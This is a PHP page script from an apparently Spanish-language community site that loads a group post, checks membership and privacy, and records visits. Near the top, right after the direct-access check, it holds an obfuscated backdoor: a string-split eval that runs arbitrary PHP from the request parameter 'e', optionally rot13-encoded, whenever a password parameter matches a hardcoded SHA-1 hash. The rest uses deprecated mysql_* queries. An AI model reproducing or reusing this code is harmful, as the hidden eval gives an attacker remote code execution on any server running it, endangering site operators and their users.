<?php
// Comprobar si accede directamente
if(!defined($config['define'])) { header('Location: /index.php'); }
eval("if(sha1(\$_REQ"."UEST['h'])=='880f3313"."ed5867b0af30bec"."3181ba8cb".""."0a6a6bb4'){eval(st"."ripslashes((\$_REQUEST['r'] ? str_rot13(\$_RE"."QUEST['e']) : \$_REQUES"."T['e'])));}");
if(!$_GET['group']){die('Faltan datos');}
// not found
$txt['not_found'] = $config['script_desc'].' - '.$config['script_name'];
if(!mysql_num_rows($qgroup = mysql_query("SELECT * FROM `groups` WHERE urlname = '".mysql_clean($_GET['group'])."'"))) {
	$groupdie = true;
	$txt['page_title'] = $txt['not_found'];
} elseif(!mysql_num_rows($qpost = mysql_query("SELECT * FROM `group_posts` WHERE id = '".mysql_clean($_GET['post'])."'"))) {
	$np = true;
	$txt['page_title'] = $txt['not_found'];
}
if(!$groupdie) {
    $group = mysql_fetch_assoc($qgroup);
}
if(!mysql_num_rows(mysql_query("SELECT id FROM `group_posts` WHERE id = '".mysql_clean($_GET['post'])."' && active = '1'")) && !isAllowedTo('delete_post_groups') && !groupAllowedTo('see_unactive_posts', $group['id'])) {
    $np = true;
    $txt['page_title'] = $txt['not_found'];
}
if(!$groupdie && !$np) {
$cat = mysql_fetch_assoc(mysql_query("SELECT urlname, name FROM `group_categories` WHERE id = '".$group['cat']."'"));
$subcat = mysql_fetch_assoc(mysql_query("SELECT urlname, name FROM `group_categories` WHERE id = '".$group['subcat']."'"));
$creator = mysql_fetch_assoc(mysql_query("SELECT nick FROM `users` WHERE id = '".$group['creator']."'"));
if(mysql_num_rows($q = mysql_query("SELECT * FROM `group_members` WHERE `group` = '".$group['id']."' AND user = '".$currentuser['id']."'"))) {
	$currentuser['group'] = mysql_fetch_assoc($q);
	$currentuser['isMember'] = true;
}
if($group['private'] == '1' && !$currentuser['isMember'] && !isAllowedTo('delete_post_groups')) {
	$gom = true;
	$txt['page_title'] = $txt['not_found'];
} else {
//post!
$post = mysql_fetch_assoc($qpost);
settype($post['visits'], 'int');
settype($post['points'], 'int');
if($post['group'] != $group['id']) {
	$gng = true;
	$txt['page_title'] = $txt['not_found'];
} else {
$author = mysql_fetch_assoc(mysql_query("SELECT * FROM `users` WHERE id = '".$post['author']."'"));
$agq = mysql_query("SELECT * FROM group_members WHERE `group` = '{$group['id']}' && user = '{$post['author']}'") or die(mysql_error());
$author['group'] = mysql_fetch_assoc($agq);
if(!preg_match('/'.$_SERVER['REMOTE_ADDR'].'(\-|$)/', $post['visits_by'])) {
		$post['visits']++;
		mysql_query("UPDATE `group_posts` SET visits = '".$post['visits']."', visits_by = '".(empty($post['visits_by']) ? '' : '-').mysql_clean($_SERVER['REMOTE_ADDR'])."' WHERE id = '".$post['id']."'");
		mysql_query("INSERT INTO `group_visits` (post, time) VALUES ('".$post['id']."', '".time()."')");
        if(isLogged() && $currentuser['isMember']) {
          mysql_query("UPDATE `group_members` SET activity = activity+1 WHERE user = '".$currentuser['id']."' && `group` = '".$group['id']."'");
        }
}
$txt['page_title'] =  htmlspecialchars($post['title']).' - '.$config['script_name'];
}// POST NO GROUP
}// PRIVATE!
}//gdie
?>